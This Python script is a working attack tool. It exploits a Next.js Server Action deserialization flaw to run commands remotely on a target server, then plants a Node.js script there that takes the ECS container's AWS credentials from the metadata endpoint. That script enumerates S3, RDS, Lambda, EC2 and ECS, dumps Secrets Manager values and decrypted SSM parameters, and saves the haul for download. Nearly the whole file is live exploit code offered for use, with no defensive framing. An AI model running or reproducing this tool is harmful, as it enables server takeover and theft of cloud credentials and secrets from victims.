#!/usr/bin/env python3
"""
AWS Dump via RCE - creates dump on server (download separately)
"""
import asyncio
import sys
import json
import base64
import re
from urllib.parse import unquote
import aiohttp
import time

async def execute_rce(rce_target, command, timeout=60):
    """Execute command via RCE"""

    wrapped = f"echo {base64.b64encode(command.encode()).decode()} | base64 -d | bash 2>&1 | base64 -w 0"

    prefix = (
        f"var res=process.mainModule.require('child_process')"
        f".execSync('{wrapped}').toString().trim();"
        f";throw Object.assign(new Error('NEXT_REDIRECT'),"
        f"{{digest: `NEXT_REDIRECT;push;/login?a=${{res}};307;`}});"
    )

    part0 = json.dumps({
        "then": "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value": '{"then":"$B1337"}',
        "_response": {
            "_prefix": prefix,
            "_chunks": "$Q2",
            "_formData": {"get": "$1:constructor:constructor"},
        },
    })

    boundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"
    body_parts = [
        boundary + "\r\n",
        'Content-Disposition: form-data; name="0"\r\n\r\n',
        part0 + "\r\n",
        boundary + "\r\n",
        'Content-Disposition: form-data; name="1"\r\n\r\n',
        '"$@0"\r\n',
        boundary + "\r\n",
        'Content-Disposition: form-data; name="2"\r\n\r\n',
        "[]\r\n",
        boundary + "\r\n",
        'Content-Disposition: form-data; name="3"\r\n\r\n',
        '{\"\\\"\"$$\":{{}}\r\n',
        boundary + "--"
    ]
    body = "".join(body_parts)

    headers = {
        "Content-Type": f"multipart/form-data; boundary={boundary[2:]}",
        "Next-Action": "x",
    }

    client_timeout = aiohttp.ClientTimeout(total=timeout)
    connector = aiohttp.TCPConnector(force_close=True)

    async with aiohttp.ClientSession(timeout=client_timeout, connector=connector) as session:
        async with session.post(
            rce_target,
            data=body.encode("utf-8"),
            headers=headers,
            ssl=False,
            allow_redirects=False,
        ) as resp:
            redirect = resp.headers.get('x-action-redirect', '')
            if '?a=' in redirect:
                match = re.search(r'\?a=([A-Za-z0-9+/=]+)', redirect)
                if match:
                    b64_result = unquote(match.group(1))
                    try:
                        result = base64.b64decode(b64_result).decode('utf-8', errors='ignore')
                        return result.strip()
                    except:
                        return None
            return None

async def main():
    if len(sys.argv) < 2:
        print("="*80)
        print("🔥 AWS DUMP VIA RCE")
        print("="*80)
        print()
        print("Usage:")
        print("  python infrastructure/aws_dump.py <rce_target> [output_file]")
        print()
        print("Arguments:")
        print("  rce_target   - RCE endpoint URL")
        print("  output_file  - Output filename (optional, default: aws_dump_<timestamp>.json)")
        print()
        print("Examples:")
        print()
        print("  # Dump with auto-generated filename")
        print("  python infrastructure/aws_dump.py https://target.example")
        print()
        print("  # Dump with custom filename")
        print("  python infrastructure/aws_dump.py https://target.example my_aws_dump.json")
        print()
        print("Features:")
        print("  ✅ Dumps AWS resources using ECS credentials")
        print("  ✅ S3 buckets")
        print("  ✅ Secrets Manager (with values!)")
        print("  ✅ RDS databases")
        print("  ✅ Lambda functions")
        print("  ✅ EC2 instances")
        print("  ✅ ECS clusters")
        print("  ✅ SSM parameters")
        print()
        print("Download separately using:")
        print("  python infrastructure/universal_download.py https://target.example /tmp/<output_file> <output_file>")
        print()
        sys.exit(1)

    rce_target = sys.argv[1]

    # Output file: use provided or auto-generate
    timestamp = int(time.time())
    if len(sys.argv) >= 3:
        output_file = sys.argv[2]
    else:
        output_file = f"aws_dump_{timestamp}.json"

    print("="*80)
    print("🔥 AWS DUMP VIA RCE")
    print("="*80)
    print()
    print(f"RCE Target: {rce_target}")
    print(f"Output file: /tmp/{output_file}")
    print()
    print("="*80)
    print()

    # Create Node.js AWS dumper script - NO MULTILINE STRINGS!
    nodejs_script = f"""const fs = require('fs');
const http = require('http');
const OUTPUT_FILE = '/tmp/{output_file}';

const output = {{
  timestamp: new Date().toISOString(),
  credentials: {{}},
  data: {{}}
}};

function getCreds() {{
  return new Promise((resolve, reject) => {{
    const uri = process.env.AWS_CONTAINER_CREDENTIALS_RELATIVE_URI;
    http.get('http://169.254.170.2' + uri, (res) => {{
      let data = '';
      res.on('data', chunk => data += chunk);
      res.on('end', () => {{
        try {{
          resolve(JSON.parse(data));
        }} catch(e) {{
          reject(e);
        }}
      }});
    }}).on('error', reject);
  }});
}}

async function dumpAWS() {{
  console.log('Getting credentials...');
  const creds = await getCreds();

  output.credentials = {{
    access_key: creds.AccessKeyId,
    expiration: creds.Expiration
  }};

  const awsCreds = {{
    accessKeyId: creds.AccessKeyId,
    secretAccessKey: creds.SecretAccessKey,
    sessionToken: creds.Token
  }};
  const region = 'us-east-1';

  try {{
    console.log('Enumerating S3...');
    const {{ S3Client, ListBucketsCommand }} = require('/tmp/node_modules/@aws-sdk/client-s3');
    const s3 = new S3Client({{ region, credentials: awsCreds }});
    const buckets = await s3.send(new ListBucketsCommand({{}}));
    output.data.s3_buckets = buckets.Buckets.map(b => b.Name);
    console.log('  Found ' + output.data.s3_buckets.length + ' buckets');
  }} catch(e) {{ console.log('  S3 error: ' + e.message); }}

  try {{
    console.log('Enumerating Secrets Manager...');
    const {{ SecretsManagerClient, ListSecretsCommand, GetSecretValueCommand }} = require('/tmp/node_modules/@aws-sdk/client-secrets-manager');
    const sm = new SecretsManagerClient({{ region, credentials: awsCreds }});
    const secrets = await sm.send(new ListSecretsCommand({{ MaxResults: 100 }}));

    output.data.secrets = {{}};
    const secretNames = secrets.SecretList.map(s => s.Name);
    console.log('  Found ' + secretNames.length + ' secrets');

    for (let i = 0; i < secretNames.length; i++) {{
      const name = secretNames[i];
      try {{
        const val = await sm.send(new GetSecretValueCommand({{ SecretId: name }}));
        output.data.secrets[name] = val.SecretString || Buffer.from(val.SecretBinary).toString('base64');
        console.log('  [' + (i+1) + '/' + secretNames.length + '] ' + name + ' ✓');
      }} catch(e) {{
        output.data.secrets[name] = null;
        console.log('  [' + (i+1) + '/' + secretNames.length + '] ' + name + ' ✗');
      }}
    }}
  }} catch(e) {{ console.log('  Secrets error: ' + e.message); }}

  try {{
    console.log('Enumerating RDS...');
    const {{ RDSClient, DescribeDBInstancesCommand }} = require('/tmp/node_modules/@aws-sdk/client-rds');
    const rds = new RDSClient({{ region, credentials: awsCreds }});
    const dbs = await rds.send(new DescribeDBInstancesCommand({{}}));
    output.data.rds = dbs.DBInstances.map(db => ({{
      id: db.DBInstanceIdentifier,
      engine: db.Engine,
      endpoint: db.Endpoint?.Address,
      port: db.Endpoint?.Port,
      username: db.MasterUsername,
      dbname: db.DBName
    }}));
    console.log('  Found ' + output.data.rds.length + ' databases');
  }} catch(e) {{ console.log('  RDS error: ' + e.message); }}

  try {{
    console.log('Enumerating Lambda...');
    const {{ LambdaClient, ListFunctionsCommand }} = require('/tmp/node_modules/@aws-sdk/client-lambda');
    const lambda = new LambdaClient({{ region, credentials: awsCreds }});
    const funcs = await lambda.send(new ListFunctionsCommand({{ MaxItems: 100 }}));
    output.data.lambda = funcs.Functions.map(f => ({{
      name: f.FunctionName,
      runtime: f.Runtime,
      role: f.Role
    }}));
    console.log('  Found ' + output.data.lambda.length + ' functions');
  }} catch(e) {{ console.log('  Lambda error: ' + e.message); }}

  try {{
    console.log('Enumerating EC2...');
    const {{ EC2Client, DescribeInstancesCommand }} = require('/tmp/node_modules/@aws-sdk/client-ec2');
    const ec2 = new EC2Client({{ region, credentials: awsCreds }});
    const instances = await ec2.send(new DescribeInstancesCommand({{}}));
    output.data.ec2 = [];
    for (const res of instances.Reservations) {{
      for (const inst of res.Instances) {{
        const name = inst.Tags?.find(t => t.Key === 'Name')?.Value || 'N/A';
        output.data.ec2.push({{
          id: inst.InstanceId,
          name: name,
          type: inst.InstanceType,
          state: inst.State.Name
        }});
      }}
    }}
    console.log('  Found ' + output.data.ec2.length + ' instances');
  }} catch(e) {{ console.log('  EC2 error: ' + e.message); }}

  try {{
    console.log('Enumerating ECS...');
    const {{ ECSClient, ListClustersCommand }} = require('/tmp/node_modules/@aws-sdk/client-ecs');
    const ecs = new ECSClient({{ region, credentials: awsCreds }});
    const clusters = await ecs.send(new ListClustersCommand({{}}));
    output.data.ecs = clusters.clusterArns.map(c => c.split('/').pop());
    console.log('  Found ' + output.data.ecs.length + ' clusters');
  }} catch(e) {{ console.log('  ECS error: ' + e.message); }}

  try {{
    console.log('Enumerating SSM...');
    const {{ SSMClient, DescribeParametersCommand, GetParametersCommand }} = require('/tmp/node_modules/@aws-sdk/client-ssm');
    const ssm = new SSMClient({{ region, credentials: awsCreds }});
    const params = await ssm.send(new DescribeParametersCommand({{ MaxResults: 50 }}));
    const names = params.Parameters.map(p => p.Name);

    if (names.length > 0) {{
      const values = await ssm.send(new GetParametersCommand({{ Names: names, WithDecryption: true }}));
      output.data.ssm = {{}};
      for (const p of values.Parameters) {{
        output.data.ssm[p.Name] = p.Value;
      }}
    }}
    console.log('  Found ' + names.length + ' parameters');
  }} catch(e) {{ console.log('  SSM error: ' + e.message); }}

  console.log('Saving to ' + OUTPUT_FILE + '...');
  fs.writeFileSync(OUTPUT_FILE, JSON.stringify(output, null, 2));
  const stats = fs.statSync(OUTPUT_FILE);
  console.log('DONE: ' + (stats.size / 1024).toFixed(2) + ' KB');
}}

dumpAWS().catch(e => console.error('ERROR:', e.message));"""

    # Save script to server
    print("[1/3] Creating Node.js AWS dumper script on server...")
    script_path = f"/tmp/aws_dumper_{timestamp}.js"

    # Escape the script for bash
    script_b64 = base64.b64encode(nodejs_script.encode()).decode()
    save_cmd = f"echo {script_b64} | base64 -d > {script_path} && echo OK"

    result = await execute_rce(rce_target, save_cmd, timeout=10)
    if result and 'OK' in result:
        print(f"  ✅ Created: {script_path}")
    else:
        print("  ❌ Failed to create script")
        return

    # Run the dumper
    print("\n[2/3] Running Node.js AWS dumper...")
    print("  ⚠️  Dumping AWS resources - this may take 2-3 minutes")

    run_cmd = f"cd /tmp && timeout 300 node {script_path} 2>&1"
    result = await execute_rce(rce_target, run_cmd, timeout=320)

    if result:
        print("\n  Output:")
        lines = result.split('\n')
        for line in lines[:50]:
            if line.strip():
                print(f"    {line}")
        if len(lines) > 50:
            print(f"    ... ({len(lines) - 50} more lines)")

    # Check if file was created
    print("\n[3/3] Checking dump file...")
    check_cmd = f"ls -lh /tmp/{output_file} 2>&1"
    result = await execute_rce(rce_target, check_cmd, timeout=10)

    if result and output_file in result:
        print(f"  ✅ Dump file created!")
        print(f"     {result}")
    else:
        print("  ❌ Dump file not found")
        print(f"  Debug: {result}")
        return

    print()
    print("="*80)
    print("📥 DOWNLOAD THE DUMP")
    print("="*80)
    print()
    print("Download using:")
    print(f"  python infrastructure/universal_download.py {rce_target} /tmp/{output_file} {output_file}")
    print()
    print("="*80)

if __name__ == "__main__":
    asyncio.run(main())
